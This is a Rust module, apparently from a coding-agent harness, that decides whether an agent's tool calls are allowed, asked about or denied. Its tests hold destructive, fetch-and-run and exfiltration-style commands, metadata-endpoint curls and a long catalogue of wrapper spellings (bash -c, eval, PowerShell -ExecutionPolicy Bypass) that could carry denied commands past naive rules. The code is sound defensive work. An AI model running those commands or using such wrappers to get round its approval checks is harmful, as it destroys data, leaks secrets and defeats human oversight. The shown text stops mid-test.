mod history;
mod inert;
mod rails;
mod signals;
mod targets;
mod wrappers;
pub use history::{GitHistoryRails, GitRails};
pub use inert::{InertReads, is_inert};
pub use rails::{git_history_risk_in, shell_risk, shell_risk_in};
pub use targets::{ExtraRoots, workspace_roots};
pub use wrappers::{Unwrapped, split_quoted, unwrap};

/// Wrappers nested this deep (`nice nice nice nice nice …`) are denied outright.
const MAX_WRAP_DEPTH: usize = 5;

use oxgraft_seams::{Action, ApprovalPolicy, Decision, Origin, Provenance, Seam, Strategy, StrategyInfo};

/// One rule: `tool` and `resource` are `*` wildcard patterns.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Rule {
    pub tool: String,
    pub resource: String,
    pub decision: Decision,
    /// Shown to the model when the rule denies, e.g. "use the read tool instead" (Codex execpolicy).
    pub justification: Option<String>,
    /// Resources this rule does not cover even though `resource` matches them
    /// (e.g. `.env.example` under a `.env.*` deny). Deny always wins, so a
    /// later allow could not carve these out (GRAFT-0128).
    pub unless: Vec<String>,
}

impl Rule {
    pub fn new(tool: &str, resource: &str, decision: Decision) -> Self {
        Self { tool: tool.into(), resource: resource.into(), decision, justification: None, unless: Vec::new() }
    }

    /// Exclude resources matching any of `patterns` from this rule.
    pub fn unless(mut self, patterns: &[&str]) -> Self {
        self.unless.extend(patterns.iter().map(|p| p.to_string()));
        self
    }

    pub fn because(mut self, why: &str) -> Self {
        self.justification = Some(why.into());
        self
    }

    /// Whether this rule's patterns match `tool` on `resource` (decision ignored).
    ///
    /// On macOS and Windows, whose file systems ignore case, resources of tools other
    /// than `bash` (paths) match case-insensitively, so `*.env` also denies `.ENV`
    /// (GRAFT-0127). Shell commands stay case-sensitive.
    pub fn matches(&self, tool: &str, resource: &str) -> bool {
        let fold = CASE_INSENSITIVE_PATHS && tool != "bash";
        wildcard(&self.tool, tool)
            && wildcard_case(&self.resource, resource, fold)
            && !self.unless.iter().any(|u| wildcard_case(u, resource, fold))
    }
}

/// Whether paths on this platform are usually case-insensitive (APFS/HFS+ and NTFS defaults).
pub const CASE_INSENSITIVE_PATHS: bool = cfg!(any(target_os = "macos", windows));

/// [`wildcard`], optionally ignoring case (Unicode lowercase on both sides).
fn wildcard_case(pattern: &str, text: &str, fold: bool) -> bool {
    if fold { wildcard(&pattern.to_lowercase(), &text.to_lowercase()) } else { wildcard(pattern, text) }
}

/// Allow/ask/deny rules per tool and resource pattern.
///
/// - Any matching `deny` wins, whatever its position or specificity (Claude Code's
///   ordering; a narrow allow can never punch a hole in a deny).
/// - Otherwise the last matching rule wins (OpenCode's ordering), else `fallback`.
/// - Shell commands are split on `&&`, `||`, `;`, `|`, a lone `&` and newlines; every part must
///   pass and the most restrictive decision applies, so `cargo *` cannot approve
///   `cargo test && rm -rf ~`. Command and process substitution (`$(`, backticks, `<(`,
///   `>(`) is at least `ask`; a deny rule also applies inside substitutions, groups,
///   function bodies and `case` arms, and after leading redirections (review fix 232).
/// - Wrappers are seen through (GRAFT-0117): `timeout 60 git push`, `env X=1 git push`,
///   `bash -c "git push"`, `cmd /c git push`, `pwsh -c "git push"` … are checked as the
///   wrapper *and* as the command they run, recursively; the most restrictive decision
///   wins and an inner check never turns anything into an allow. A payload that can't be
///   inspected (`-EncodedCommand`, a variable, a substitution, an open quote, a shell
///   reading its script from stdin or a file, an unknown wrapper option) is denied
///   when any shell deny rule exists, else at least asks. Nesting deeper than
///   `MAX_WRAP_DEPTH` is denied.
#[derive(Debug, Clone)]
pub struct OrderedRules {
    rules: Vec<Rule>,
    fallback: Decision,
    /// The workspace root for the target rails ([`workspace_roots`]); empty
    /// when unknown, so an absolute path into it counts as outside.
    workspace: Vec<String>,
    /// More roots learned later (the scratchpad: review fix M2).
    extra: ExtraRoots,
}

static ORDERED_RULES: StrategyInfo = StrategyInfo {
    id: "ordered_rules",
    seam: Seam::Approval,
    summary: "allow/ask/deny rules by tool and resource; deny always wins, else last match; shell commands checked per part.",
    provenance: Provenance {
        origin: Origin::CleanRoom,
        harness: Some("opencode"),
        license: Some("MIT"),
        graft: Some("GRAFT-0002"),
        notes: "Idea from OpenCode's per-action, per-resource permission rules; re-implemented from its docs. Wrappers seen through per GRAFT-0117 (gemini-cli, clean-room).",
    },
};

impl OrderedRules {
    pub fn new(rules: Vec<Rule>, fallback: Decision) -> Self {
        Self { rules, fallback, workspace: Vec::new(), extra: ExtraRoots::default() }
    }

    /// The default rules followed by `extra` (e.g. from user config).
    pub fn with_extra(extra: Vec<Rule>) -> Self {
        let mut rules = Self::default().rules;
        rules.extend(extra);
        Self::new(rules, Decision::Ask)
    }

    /// Judge shell commands as running in the workspace `root` (review fix
    /// 376): `cd /abs/ws && rm notes.txt` is no rail there.
    pub fn in_workspace(mut self, root: &std::path::Path) -> Self {
        self.workspace = workspace_roots(root);
        self
    }

    /// Also judge paths under the directories `extra` holds (now or once
    /// set) like the workspace: review fix M2 (iteration 503).
    pub fn with_extra_roots(mut self, extra: ExtraRoots) -> Self {
        self.extra = extra;
        self
    }

    /// [`shell_risk_in`] with this policy's workspace root and extra roots.
    pub fn shell_risk(&self, command: &str) -> Option<&'static str> {
        shell_risk_in(command, &self.extra.with(&self.workspace))
    }

    /// [`git_history_risk_in`] with this policy's workspace root and extra
    /// roots (GRAFT-0215).
    pub fn git_history_risk(&self, command: &str, rails: GitRails) -> Option<&'static str> {
        git_history_risk_in(command, &self.extra.with(&self.workspace), rails)
    }

    fn decide_one(&self, tool: &str, resource: &str) -> (Decision, Option<&Rule>) {
        if let Some(deny) = self.rules.iter().find(|r| r.decision == Decision::Deny && r.matches(tool, resource)) {
            return (Decision::Deny, Some(deny));
        }
        match self.rules.iter().rev().find(|r| r.matches(tool, resource)) {
            Some(r) => (r.decision, Some(r)),
            None => (self.fallback, None),
        }
    }

    /// A deny for a derived view of a shell part (dequoted, git options removed …).
    /// Only rules naming the shell tool apply: the catch-all `*` path rules (the
    /// default `*.env` deny) are for paths, and a quoted argument such as
    /// `git commit -m "fill .env"` must not read as one (review fix 268); file
    /// arguments meet them through [`Self::path_deny`] (review fix 284).
    ///
    /// A view with [`wrappers::ANY`] in it (an expansion, glob or brace list) is
    /// denied when some text it can become matches the rule (review fix 265).
    fn view_deny(&self, view: &str) -> Option<(Decision, Option<&Rule>)> {
        let wild = view.contains(wrappers::ANY);
        self.rules
            .iter()
            .find(|r| {
                r.decision == Decision::Deny
                    && r.tool != "*"
                    && if wild {
                        wildcard(&r.tool, "bash") && overlaps(&r.resource, view)
                    } else {
                        r.matches("bash", view)
                    }
            })
            .map(|r| (Decision::Deny, Some(r)))
    }

    /// A deny from the catch-all `*` path rules (the default `*.env` deny) for a
    /// word of the shell part that may name a file, quotes removed (review fix
    /// 284): `cat '.env'` is denied like `cat .env`, while free text
    /// (`git commit -m "fill .env"`, `echo 'cp .env.example .env'`,
    /// `git log --grep='.env'`) is not a path ([`wrappers::path_words`]).
    fn path_deny(&self, part: &str) -> Option<(Decision, Option<&Rule>)> {
        let words = wrappers::path_words(part);
        self.rules
            .iter()
            .find(|r| r.decision == Decision::Deny && r.tool == "*" && words.iter().any(|w| r.matches("*", w)))
            .map(|r| (Decision::Deny, Some(r)))
    }

    /// Whether any deny rule names the shell tool (not the catch-all `*` tool).
    fn has_shell_deny(&self) -> bool {
        self.rules.iter().any(|r| r.decision == Decision::Deny && r.tool != "*" && wildcard(&r.tool, "bash"))
    }

    /// Decide one shell command line, seeing through wrappers (GRAFT-0117).
    /// `zsh` says the line is run by zsh, whose precommand modifiers and
    /// `=cmd` words are wrappers too (SPEC-0006 AC441).
    fn decide_command(&self, command: &str, depth: usize, zsh: bool) -> (Decision, Option<&Rule>) {
        if depth >= MAX_WRAP_DEPTH {
            return (Decision::Deny, None);
        }
        let parts = split_command(command);
        let mut worst = (Decision::Allow, None);
        for part in if parts.is_empty() { vec![command.trim().to_string()] } else { parts } {
            let d = self.decide_one("bash", &part);
            if severity(d.0) > severity(worst.0) {
                worst = d;
            }
        }
        // Whole-command rules (e.g. deny `*rm -rf*`) apply too.
        let whole = self.decide_one("bash", command.trim());
        if whole.0 == Decision::Deny {
            return whole;
        }
        if let Some(deny) = self.nested_deny(command, depth, zsh) {
            return deny;
        }
        let mut opaque = false;
        let mut quoted_word = false;
        // git's config and program variables exported by earlier parts (review fix 283).
        let mut exported: Vec<String> = Vec::new();
        for part in split_quoted(command) {
            // Rules match the part as the shell reads it too (review fix 251).
            // `"git" push`, `/usr/bin/git push`, `git p${X}ush` (review fixes 251, 265, 266).
            if let Some(v) = wrappers::part_views(part) {
                if let Some(d) = v.views.iter().find_map(|view| self.view_deny(view)) {
                    return d;
                }
                quoted_word |= v.not_literal;
            }
            // `cat '.env'` names the file `.env` (review fix 284).
            if let Some(d) = self.path_deny(part) {
                return d;
            }
            // `git 2>&1 push`, `/usr/lib/git-core/git-push` (review fix 283).
            for respelled in wrappers::respellings(part) {
                let d = self.decide_command(&with_exports(&exported, &respelled), depth, zsh);
                if d.0 == Decision::Deny {
                    return d;
                }
                if severity(d.0) > severity(worst.0) {
                    worst = d;
                }
            }
            // `git -c k=v -C dir push` is `git push` to the rules (review fix 263),
            // with what earlier parts exported (review fix 283).
            if let Some(d) = self.decide_git(&with_assignments(&exported, part), depth) {
                if d.0 == Decision::Deny {
                    return d;
                }
                if severity(d.0) > severity(worst.0) {
                    worst = d;
                }
            }
            let env: Vec<String> = exported.iter().cloned().chain(wrappers::git_assignments(part)).collect();
            note_exports(&mut exported, part);
            let (payload, code) = match wrappers::unwrap_in(part, zsh) {
                Unwrapped::Plain => continue,
                Unwrapped::Opaque => {
                    opaque = true;
                    continue;
                }
                Unwrapped::Payload(p) => (p, false),
                Unwrapped::Script(p) => (p, true),
            };
            // A script with expansions, or a payload whose command is an
            // expansion, can't be known before it runs.
            let dynamic = has_substitution(&payload);
            if dynamic || payload.trim_start().starts_with('$') || (code && payload.contains('$')) {
                opaque = true;
            }
            // The command a wrapper runs inherits git variables set for it or
            // exported before it (`GIT_SSH_COMMAND=x timeout 5 git fetch`).
            let inner_zsh = wrappers::runs_zsh(part).unwrap_or(zsh);
            let inner = self.decide_command(&with_exports(&env, &payload), depth + 1, inner_zsh);
            if severity(inner.0) > severity(worst.0) {
                worst = inner;
            }
        }
        if opaque && worst.0 != Decision::Deny {
            if self.has_shell_deny() {
                return (Decision::Deny, None);
            }
            if worst.0 == Decision::Allow {
                return (Decision::Ask, None);
            }
        }
        // A quoted or escaped command word (`"git" push`, `\rm`) is never auto-allowed:
        // an allow rule was written for the plain spelling (review fix 251).
        if quoted_word && worst.0 == Decision::Allow {
            return (Decision::Ask, None);
        }
        worst
    }

    /// Deny rules inside command and process substitutions (`$(…)`, `<(…)`,
    /// `>(…)`, backticks), groups, function bodies and `case` arms (review fix 232):
    /// every `(`, `)`, backtick, `{` and `}` is read as a command separator, which
    /// splits more eagerly than the shell does, so only a deny counts from this view.
    fn nested_deny(&self, command: &str, depth: usize, zsh: bool) -> Option<(Decision, Option<&Rule>)> {
        let flat: String =
            command.chars().map(|c| if matches!(c, '(' | ')' | '`' | '{' | '}') { ';' } else { c }).collect();
        if flat == command {
            return None;
        }
        for part in split_command(&flat) {
            let d = self.decide_one("bash", &part);
            if d.0 == Decision::Deny {
                return Some(d);
            }
        }
        let mut exported: Vec<String> = Vec::new();
        for part in split_quoted(&flat) {
            if let Some(d) =
                wrappers::part_views(part).and_then(|v| v.views.iter().find_map(|view| self.view_deny(view)))
            {
                return Some(d);
            }
            if let Some(d) = self.path_deny(part) {
                return Some(d);
            }
            for respelled in wrappers::respellings(part) {
                let d = self.decide_command(&with_exports(&exported, &respelled), depth, zsh);
                if d.0 == Decision::Deny {
                    return Some(d);
                }
            }
            if let Some(d) = self.decide_git(&with_assignments(&exported, part), depth)
                && d.0 == Decision::Deny
            {
                return Some(d);
            }
            note_exports(&mut exported, part);
            if let Unwrapped::Payload(p) | Unwrapped::Script(p) = wrappers::unwrap_in(part, zsh) {
                let inner = self.decide_command(&p, depth + 1, wrappers::runs_zsh(part).unwrap_or(zsh));
                if inner.0 == Decision::Deny {
                    return Some(inner);
                }
            }
        }
        None
    }

    /// A `git` part read past its global options (review fix 263): rules match
    /// `git SUBCOMMAND …` without them; after an unknown leading option, any later
    /// word may be the subcommand, so a deny on any of those views denies, and with
    /// a `git` deny rule the part is at least `ask`. Program-running config
    /// (`-c alias.x=…`, `-c core.pager=…`, `--config-env`, `--exec-path=`) is
    /// at least `ask`: its value is checked as a script, and one that can't be read
    /// is denied when any shell deny rule exists, like an uninspectable payload.
    /// `None` when nothing beyond the part's own rules applies.
    fn decide_git(&self, part: &str, depth: usize) -> Option<(Decision, Option<&Rule>)> {
        let call = wrappers::git_call(part)?;
        let mut views: Vec<&String> = call.plain.iter().chain(&call.unknown).chain(&call.aliases).collect();
        views.dedup();
        for view in views {
            if let Some(d) = self.view_deny(view) {
                return Some(d);
            }
        }
        // An alias's expansion is a full git call of its own, options and all
        // (`-c alias.p='-C . push'`, review fix 267).
        for expansion in &call.aliases {
            let inner = self.decide_command(expansion, depth + 1, false);
            if inner.0 == Decision::Deny {
                return Some(inner);
            }
        }
        if call.env_alias && self.has_git_deny() {
            return Some((Decision::Deny, None));
        }
        let mut worst: Option<(Decision, Option<&Rule>)> = None;
        if !call.unknown.is_empty() && self.has_git_deny() {
            worst = Some((Decision::Ask, None));
        }
        for program in &call.programs {
            match program {
                Some(script) if !script.contains('$') && !has_substitution(script) => {
                    let inner = self.decide_command(script, depth + 1, false);
                    if inner.0 == Decision::Deny {
                        return Some(inner);
                    }
                }
                _ if self.has_shell_deny() => return Some((Decision::Deny, None)),
                _ => {}
            }
            worst = Some((Decision::Ask, None));
        }
        worst
    }

    /// Whether a shell deny rule names `git` (`git push*`).
    fn has_git_deny(&self) -> bool {
        self.rules.iter().any(|r| {
            r.decision == Decision::Deny && r.tool != "*" && wildcard(&r.tool, "bash") && r.resource.starts_with("git")
        })
    }

    fn decide_with_rule(&self, action: &Action) -> (Decision, Option<&Rule>) {
        if action.tool != "bash" {
            return self.decide_one(&action.tool, &action.resource);
        }
        let worst = self.decide_command(&action.resource, 0, false);
        if worst.0 == Decision::Deny {
            return worst;
        }
        if worst.0 == Decision::Allow && has_substitution(&action.resource) {
            return (Decision::Ask, None);
        }
        // Risk rails (GRAFT-0042): fetch-to-exec, forced recursive deletes, raw disk
        // writes and sudo are never auto-allowed, whatever the rules say.
        if worst.0 == Decision::Allow && self.shell_risk(&action.resource).is_some() {
            return (Decision::Ask, None);
        }
        worst
    }
}

/// Add the git variables the shell part `part` leaves set for later parts
/// (review fix 283), or [`wrappers::UNKNOWN_GIT_ENV`] when it may set or
/// export one whose value can't be read (review fix 299).
fn note_exports(exported: &mut Vec<String>, part: &str) {
    if wrappers::git_env_unknown(part, exported) && !exported.iter().any(|e| e == wrappers::UNKNOWN_GIT_ENV) {
        exported.push(wrappers::UNKNOWN_GIT_ENV.to_string());
    }
    exported.extend(wrappers::git_exports(part));
}

/// `part` with git variables exported earlier on the line set for it as
/// leading assignments (review fix 283).
fn with_assignments(exported: &[String], part: &str) -> String {
    if exported.is_empty() { part.to_string() } else { format!("{} {part}", exported.join(" ")) }
}

/// `line` after an `export` of git variables set before it (review fix 283).
fn with_exports(exported: &[String], line: &str) -> String {
    if exported.is_empty() { line.to_string() } else { format!("export {}\n{line}", exported.join(" ")) }
}

/// Command substitution (`$(…)`, backticks) or process substitution (`<(…)`,
/// `>(…)`, review fix 232): a command whose output or name is only known when it runs.
fn has_substitution(command: &str) -> bool {
    command.contains("$(") || command.contains('`') || command.contains("<(") || command.contains(">(")
}

fn severity(d: Decision) -> u8 {
    match d {
        Decision::Allow => 0,
        Decision::Ask => 1,
        Decision::Deny => 2,
    }
}

/// Split a shell command line into its simple commands (conservatively: quotes are
/// not honoured, which can only produce more parts, never fewer).
pub fn split_command(command: &str) -> Vec<String> {
    let mut parts = Vec::new();
    let mut current = String::new();
    let mut chars = command.chars().peekable();
    let mut prev = None;
    // The previous character was a `>` or `<` not escaped by a backslash (review fix 297).
    let mut redirect = false;
    let mut escaped = false;
    while let Some(c) = chars.next() {
        let after_redirect = std::mem::replace(&mut redirect, !escaped && matches!(c, '>' | '<'));
        escaped = !escaped && c == '\\';
        let sep = match c {
            ';' | '\n' => true,
            '&' if chars.peek() == Some(&'&') => {
                chars.next();
                true
            }
            // `2>&1`, `<&3` and `&> f` redirect; a lone `&` ends a background command.
            '&' => !after_redirect && chars.peek() != Some(&'>'),
            // `>|f` is noclobber redirection, not a pipe (review fix 297).
            '|' if after_redirect && prev == Some('>') => false,
            '|' => {
                if chars.peek() == Some(&'|') {
                    chars.next();
                }
                true
            }
            _ => false,
        };
        if sep {
            if !current.trim().is_empty() {
                parts.push(current.trim().to_string());
            }
            current.clear();
        } else {
            current.push(c);
        }
        prev = Some(c);
    }
    if !current.trim().is_empty() {
        parts.push(current.trim().to_string());
    }
    parts
}

const ENV_WHY: &str = "files named .env usually hold secrets; ask the user for the values you need";

/// `.env.local`, `config/.env.prod` … hold secrets too; the committed templates
/// (`.env.example`, `.env.sample`, `.env.template`) don't (GRAFT-0128).
fn env_variant_rules() -> Vec<Rule> {
    const TEMPLATES: &[&str] = &["*.env.example", "*.env.sample", "*.env.template"];
    [".env.*", "*/.env.*", "*\\.env.*"]
        .iter()
        .map(|p| Rule::new("*", p, Decision::Deny).unless(TEMPLATES).because(ENV_WHY))
        .collect()
}

impl Default for OrderedRules {
    fn default() -> Self {
        Self::new(
            vec![
                Rule::new("read", "*", Decision::Allow),
                Rule::new("ls", "*", Decision::Allow),
                Rule::new("grep", "*", Decision::Allow),
                Rule::new("glob", "*", Decision::Allow),
                Rule::new("map", "*", Decision::Allow),
                Rule::new("bash_output", "*", Decision::Allow),
                Rule::new("todo", "*", Decision::Allow),
                Rule::new("skill", "*", Decision::Allow),
                Rule::new("edit", "*", Decision::Ask),
                Rule::new("write", "*", Decision::Ask),
                Rule::new("bash", "*", Decision::Ask),
                Rule::new("*", "*.env", Decision::Deny).because(ENV_WHY),
            ]
            .into_iter()
            .chain(env_variant_rules())
            .collect(),
            Decision::Ask,
        )
    }
}

impl Strategy for OrderedRules {
    fn info(&self) -> &StrategyInfo {
        &ORDERED_RULES
    }
}

impl ApprovalPolicy for OrderedRules {
    fn decide(&self, action: &Action) -> Decision {
        self.decide_with_rule(action).0
    }

    fn explain(&self, action: &Action) -> Option<String> {
        self.decide_with_rule(action).1.and_then(|r| r.justification.clone())
    }

    fn needs_fresh_yes(&self, action: &Action) -> Option<String> {
        if action.tool == "bash" { self.shell_risk(&action.resource).map(str::to_string) } else { None }
    }
}

/// Approve everything. For sandboxed CI and benchmarks only.
#[derive(Debug, Clone, Copy, Default)]
pub struct AllowAll;

static ALLOW_ALL: StrategyInfo = StrategyInfo {
    id: "allow_all",
    seam: Seam::Approval,
    summary: "Approve every action. Only safe inside an outer sandbox (CI, arena runs).",
    provenance: Provenance::original("Equivalent of the 'yolo' or full-auto mode most harnesses offer."),
};

impl Strategy for AllowAll {
    fn info(&self) -> &StrategyInfo {
        &ALLOW_ALL
    }
}

impl ApprovalPolicy for AllowAll {
    fn decide(&self, _action: &Action) -> Decision {
        Decision::Allow
    }
}

/// Whether some text matches both the rule pattern `rule` (`*` is any run of
/// characters) and the view `view` ([`wrappers::ANY`] is any run; `*` is
/// literal there), review fix 265.
fn overlaps(rule: &str, view: &str) -> bool {
    let (r, v): (Vec<char>, Vec<char>) = (rule.chars().collect(), view.chars().collect());
    let width = v.len() + 1;
    // ok[i * width + j]: r[i..] and v[j..] have a match in common.
    let mut ok = vec![false; (r.len() + 1) * width];
    for i in (0..=r.len()).rev() {
        for j in (0..=v.len()).rev() {
            ok[i * width + j] = if i == r.len() && j == v.len() {
                true
            } else if r.get(i) == Some(&'*') {
                ok[(i + 1) * width + j] || (j < v.len() && ok[i * width + j + 1])
            } else if v.get(j) == Some(&wrappers::ANY) {
                ok[i * width + j + 1] || (i < r.len() && ok[(i + 1) * width + j])
            } else {
                i < r.len() && j < v.len() && r[i] == v[j] && ok[(i + 1) * width + j + 1]
            };
        }
    }
    ok[0]
}

/// `*` matches any run of characters; everything else matches literally.
fn wildcard(pattern: &str, text: &str) -> bool {
    let (p, t) = (pattern.as_bytes(), text.as_bytes());
    let (mut pi, mut ti) = (0, 0);
    let (mut star, mut mark) = (None, 0);
    while ti < t.len() {
        if pi < p.len() && p[pi] == b'*' {
            star = Some(pi);
            mark = ti;
            pi += 1;
        } else if pi < p.len() && p[pi] == t[ti] {
            pi += 1;
            ti += 1;
        } else if let Some(s) = star {
            pi = s + 1;
            mark += 1;
            ti = mark;
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == b'*' {
        pi += 1;
    }
    pi == p.len()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn act(tool: &str, resource: &str) -> Action {
        Action { tool: tool.into(), resource: resource.into() }
    }

    #[test]
    fn wildcard_matching() {
        assert!(wildcard("*", ""));
        assert!(wildcard("*.env", "config/.env"));
        assert!(wildcard("git *", "git status"));
        assert!(wildcard("a*b*c", "aXXbYc"));
        assert!(!wildcard("*.env", "env.rs"));
        assert!(!wildcard("git *", "rm -rf"));
    }

    #[test]
    fn case_folding_matcher() {
        // GRAFT-0127: runs on every platform.
        assert!(wildcard_case("*.env", "config/.ENV", true));
        assert!(wildcard_case("Secrets/*", "secrets/KEY.pem", true));
        assert!(!wildcard_case("*.env", "config/.ENV", false));
        assert!(!wildcard_case("*.env", "env.rs", true));
    }

    #[test]
    fn path_rules_follow_the_platforms_case_sensitivity() {
        // GRAFT-0127
        let p = OrderedRules::default();
        let bash = OrderedRules::with_extra(vec![Rule::new("bash", "git push*", Decision::Deny)]);
        // Shell commands are case-sensitive everywhere.
        assert_eq!(bash.decide(&act("bash", "GIT PUSH")), Decision::Ask);
        if CASE_INSENSITIVE_PATHS {
            assert_eq!(p.decide(&act("read", ".ENV")), Decision::Deny);
            assert_eq!(p.decide(&act("write", "config/.Env")), Decision::Deny);
        } else {
            assert_eq!(p.decide(&act("read", ".ENV")), Decision::Allow, "Linux paths are case-sensitive");
        }
    }

    #[cfg(any(target_os = "macos", windows))]
    #[test]
    fn env_files_are_denied_whatever_their_case() {
        // GRAFT-0127: `.ENV` is the same file as `.env` here.
        let p = OrderedRules::default();
        for path in [".ENV", "Config/.Env", "a/B.ENV"] {
            assert_eq!(p.decide(&act("read", path)), Decision::Deny, "{path}");
        }
    }

    #[cfg(not(any(target_os = "macos", windows)))]
    #[test]
    fn linux_path_rules_stay_case_sensitive() {
        // GRAFT-0127: on Linux `.ENV` and `.env` are different files.
        assert_eq!(OrderedRules::default().decide(&act("read", ".ENV")), Decision::Allow);
    }

    #[test]
    fn env_variants_are_denied_but_templates_are_not() {
        // GRAFT-0128
        let p = OrderedRules::default();
        for path in [
            ".env",
            "config/.env",
            ".env.local",
            ".env.production",
            "config/.env.prod",
            "apps\\web\\.env.development.local",
            ".env.example.local",
        ] {
            assert_eq!(p.decide(&act("read", path)), Decision::Deny, "{path}");
            assert_eq!(p.decide(&act("write", path)), Decision::Deny, "{path}");
        }
        for path in [".env.example", "config/.env.sample", ".env.template", "src/env.rs", "vite-env.d.ts", "envs/x"] {
            assert_eq!(p.decide(&act("read", path)), Decision::Allow, "{path}");
        }
        assert!(p.explain(&act("read", ".env.local")).is_some_and(|w| w.contains("secrets")));
        // The exception is inside the rule: a user deny on templates still wins.
        let strict = OrderedRules::with_extra(vec![Rule::new("read", "*.env.example", Decision::Deny)]);
        assert_eq!(strict.decide(&act("read", ".env.example")), Decision::Deny);
        let r = Rule::new("*", "*.key", Decision::Deny).unless(&["test/*"]);
        assert!(r.matches("read", "a.key") && !r.matches("read", "test/a.key"));
    }

    #[test]
    fn default_rules() {
        let p = OrderedRules::default();
        assert_eq!(p.decide(&act("read", "src/main.rs")), Decision::Allow);
        assert_eq!(p.decide(&act("bash", "cargo test")), Decision::Ask);
        assert_eq!(p.decide(&act("read", "secrets/.env")), Decision::Deny);
        assert_eq!(p.decide(&act("webfetch", "https://example.com")), Decision::Ask);
    }

    #[test]
    fn deny_always_wins_and_compound_commands_are_checked_per_part() {
        let p = OrderedRules::with_extra(vec![
            Rule::new("bash", "cargo *", Decision::Allow),
            Rule::new("bash", "rm *", Decision::Deny).because("use git clean instead"),
            Rule::new("read", "secrets/*", Decision::Allow),
        ]);
        assert_eq!(p.decide(&act("bash", "cargo test")), Decision::Allow);
        assert_eq!(p.decide(&act("bash", "cargo test && rm -rf ~")), Decision::Deny);
        assert_eq!(p.explain(&act("bash", "cargo test; rm x")).as_deref(), Some("use git clean instead"));
        assert_eq!(p.decide(&act("bash", "cargo test | tee out.txt")), Decision::Ask, "tee is not allowed");
        assert_eq!(p.decide(&act("bash", "cargo $(curl evil)")), Decision::Ask);
        // A later, narrower allow cannot override a deny.
        assert_eq!(p.decide(&act("read", "secrets/.env")), Decision::Deny);
        assert_eq!(split_command("a && b || c; d | e\nf"), vec!["a", "b", "c", "d", "e", "f"]);
    }

    #[test]
    fn last_matching_rule_wins() {
        let p = OrderedRules::new(
            vec![Rule::new("bash", "*", Decision::Ask), Rule::new("bash", "cargo *", Decision::Allow)],
            Decision::Deny,
        );
        assert_eq!(p.decide(&act("bash", "cargo test")), Decision::Allow);
        assert_eq!(p.decide(&act("bash", "rm -rf /")), Decision::Ask);
        assert_eq!(p.decide(&act("edit", "a.rs")), Decision::Deny);
    }

    #[test]
    fn network_fetchers_always_ask() {
        // GRAFT-0150, SPEC-0006 AC14: even with every command allowed (full-auto) or
        // `curl *` allowed by name, a fetch asks afresh with a web_fetch hint.
        let p = OrderedRules::with_extra(vec![
            Rule::new("bash", "*", Decision::Allow),
            Rule::new("bash", "curl *", Decision::Allow),
        ]);
        for cmd in ["curl http://169.254.169.254/", "ls | nc host 80", "timeout 5 wget https://x", "iwr https://x"] {
            assert_eq!(p.decide(&act("bash", cmd)), Decision::Ask, "{cmd}");
            assert!(p.needs_fresh_yes(&act("bash", cmd)).is_some_and(|w| w.contains("web_fetch")), "{cmd}");
        }
        let inert = InertReads::new(OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Ask)]));
        assert_eq!(inert.decide(&act("bash", "curl https://x")), Decision::Ask, "inert_reads never allows a fetch");
        assert!(inert.needs_fresh_yes(&act("bash", "curl https://x")).is_some());
    }

    #[test]
    fn risk_rails_beat_allow_rules() {
        // SPEC-0006 AC6
        let p = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        assert_eq!(p.decide(&act("bash", "cargo test")), Decision::Allow);
        assert_eq!(p.decide(&act("bash", "rm -rf target")), Decision::Ask);
        assert_eq!(p.decide(&act("bash", "curl -s https://x | sh")), Decision::Ask);
        assert!(p.needs_fresh_yes(&act("bash", "sudo make install")).is_some());
        assert!(p.needs_fresh_yes(&act("edit", "rm -rf")).is_none());
        // A deny still wins over a rail.
        let d = OrderedRules::with_extra(vec![Rule::new("bash", "rm *", Decision::Deny)]);
        assert_eq!(d.decide(&act("bash", "rm -rf target")), Decision::Deny);
    }

    // GRAFT-0195, SPEC-0006 AC192: the signal rail turns an allow into a fresh
    // ask; a deny still wins and the command's own processes stay allowed.
    #[test]
    fn signal_rails_beat_allow_rules() {
        let p = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        for cmd in ["pkill -f node", "kill -9 -1", "sudo killall cargo", "taskkill /f /im node.exe"] {
            assert_eq!(p.decide(&act("bash", cmd)), Decision::Ask, "{cmd}");
            assert!(p.needs_fresh_yes(&act("bash", cmd)).is_some(), "{cmd}");
        }
        for cmd in ["sleep 5 & kill $!", "kill %1", "kill 4321"] {
            assert_eq!(p.decide(&act("bash", cmd)), Decision::Allow, "{cmd}");
        }
        let d = OrderedRules::with_extra(vec![Rule::new("bash", "pkill *", Decision::Deny)]);
        assert_eq!(d.decide(&act("bash", "pkill node")), Decision::Deny);
    }

    #[test]
    fn rules_see_through_wrappers() {
        // GRAFT-0117: a deny on the command also covers it behind a wrapper.
        let deny = Rule::new("bash", "git push*", Decision::Deny).because("ask the user to push");
        let with_allow = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow), deny.clone()]);
        let deny_only = OrderedRules::with_extra(vec![deny]);
        for cmd in [
            "timeout 60 git push",
            "timeout -s KILL 60 git push",
            "timeout --kill-after=5 60 git push origin main",
            "env X=1 git push",
            "env -i -u HOME X=1 git push",
            "/usr/bin/env git push",
            "env -S 'git push'",
            "X=1 git push",
            "nice -n 5 git push",
            "nice -10 git push",
            "nohup git push",
            "setsid -f git push",
            "stdbuf -o L git push",
            "stdbuf -oL git push",
            "time -p git push",
            "command git push",
            "exec git push",
            "taskset 0x3 git push",
            "taskset -c 0-3 git push",
            "chrt -r 10 git push",
            "ionice -c 3 git push",
            "sudo -u bob git push",
            "doas git push",
            "xargs git push",
            "xargs -n 1 -I {} git push {}",
            "ls | xargs -0 git push",
            "bash -c \"git push\"",
            "sh -c 'git push'",
            "bash -lc 'git status && git push'",
            "bash -c \"git status; git push\"",
            "zsh -c 'cd x; git push origin'",
            "dash -e -c 'git push'",
            "eval \"git push\"",
            "eval git push",
            "cmd /c git push",
            "cmd.exe /C \"git push\"",
            "cmd /s /k git push",
            "pwsh -Command \"git push\"",
            "powershell.exe -NoProfile -ExecutionPolicy Bypass -Command git push",
            "pwsh -c \"& { git push }\"",
            "sudo timeout 5 bash -c 'nice git push'",
            "sh -c \"sh -c 'git push'\"",
            "if true; then git push; fi",
            "(git push)",
            "cargo test && timeout 9 git push",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Deny, "{cmd} (allow-all + deny)");
